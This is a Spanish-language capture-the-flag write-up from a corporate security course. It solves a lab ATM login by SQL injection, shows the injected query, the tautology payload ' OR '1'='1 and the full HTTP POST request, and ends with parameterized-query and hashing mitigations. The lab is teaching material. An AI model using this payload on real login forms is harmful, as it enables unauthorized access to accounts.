![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-IX%20SQLi-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-Lab%20Home%20Banking-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-SQLi%20Authentication%20Bypass-critical)

# 🏦 Laboratorio "Home Banking" — Authentication Bypass por SQLi

> ℹ️ **Nota:** Entrega del **Módulo IX (SQL Injection)** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar). Challenge-id `3`. Estado: **Resuelto / Completado**.

---

## 🧠 Enunciado

> Un cajero automático (ATM) de home banking pide un **PIN** para ingresar. Entrá al sistema y obtené la flag.

---

## 🔍 Análisis

La pantalla de login del ATM tiene un único campo (`txtPin`) que se envía por `POST /index.php`. El backend arma la consulta de validación concatenando el PIN directamente en el SQL, algo equivalente a:

```sql
SELECT * FROM cuentas WHERE pin = '<txtPin>'
```

Al no parametrizar, el valor del PIN **rompe las comillas** y permite inyectar lógica booleana. No hace falta conocer ningún PIN válido: alcanza con que el `WHERE` devuelva **al menos una fila**.

### Confirmación de la inyección
- `txtPin = '` → error SQL / comportamiento anómalo (comilla desbalanceada) → **confirma concatenación directa**.
- La aplicación considera "autenticado" si la query devuelve filas.

---

## 💥 Explotación

Payload clásico de **tautología** en el campo `txtPin`:

```
' OR '1'='1
```

La consulta resultante queda:

```sql
SELECT * FROM cuentas WHERE pin = '' OR '1'='1'
```

El `OR '1'='1'` es siempre verdadero → el `WHERE` devuelve todas las filas → el backend da por válida la autenticación.

**Request:**

```http
POST /index.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

txtPin=' OR '1'='1
```

**Respuesta:** `"Ingreso exitoso... pasaste el desafío: <flag>"`.

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Vector | **SQLi (auth bypass)** en `txtPin` del `POST /index.php` |
| Payload | `' OR '1'='1` |
| **Flag** | `‹32 hex — capturado en el solve; lab marcado Completado en la plataforma›` |

Juez: **válido** → laboratorio **Resuelto**. ✅

---

## 🔓 Vulnerabilidades

1. **SQL Injection** por concatenación del PIN en la query de autenticación (CWE-89).
2. **Authentication bypass**: la autorización depende de "¿la query devolvió filas?" en vez de comparar credenciales de forma segura.

## 🛡️ Mitigación (.NET / buenas prácticas)

- **Consultas parametrizadas** siempre (nunca concatenar input en SQL):
  ```csharp
  var cmd = new SqlCommand("SELECT Id FROM Cuentas WHERE Pin = @pin", conn);
  cmd.Parameters.Add("@pin", SqlDbType.NVarChar).Value = pin;
  ```
- No usar la presencia de filas como prueba de identidad: validar el PIN con **hash + comparación en tiempo constante** y gestionar la sesión server-side.
- **Lockout / rate limiting** sobre intentos de PIN; los PIN cortos además son brute-forceables.
- Principio de **mínimo privilegio** en el usuario de BD.
